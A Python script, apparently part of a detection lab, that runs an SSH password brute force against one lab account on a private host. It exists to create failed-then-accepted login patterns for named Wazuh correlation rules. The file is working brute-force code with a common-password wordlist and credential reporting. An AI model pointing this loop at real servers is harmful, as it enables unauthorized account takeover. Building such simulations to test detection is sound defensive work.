#!/usr/bin/env python3
"""Incident 1 - SSH brute force (MITRE T1110.001).
Tries a short wordlist against one lab account on srv-web01, then the real
password. Confined to the lab LAN target. Produces many 'Failed password'
lines in auth.log followed by one 'Accepted password' - exactly the pattern
Wazuh rules 100210 (burst) and 100211 (success-after-burst) correlate.

Password auth is driven through a real pseudo-terminal (see _sshpw.py) because
OpenSSH will not read the password from stdin.
"""
import sys, time, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _sshpw import ssh_run

TARGET = sys.argv[1] if len(sys.argv) > 1 else "10.20.20.10"
USER = "webadmin"
WORDLIST = ["123456", "password", "admin", "letmein", "qwerty", "root",
            "welcome", "Password1", "changeme", "Summer2023!",
            "Summer2024!"]  # last one is the real lab password

print(f"[*] Incident 1: SSH brute force against {USER}@{TARGET} "
      f"({len(WORDLIST)} passwords)")
found = None
for pw in WORDLIST:
    try:
        ok, _ = ssh_run(USER, TARGET, pw, "id")
    except Exception as e:
        print("  err", e); ok = False
    print(f"  {USER}:{pw:14s} -> {'SUCCESS' if ok else 'failed'}", flush=True)
    if ok:
        found = pw
        break
    time.sleep(0.5)
if found:
    print(f"[+] Credentials found: {USER}:{found}")
else:
    print("[!] No valid credential recovered")
print("[*] Incident 1 complete")
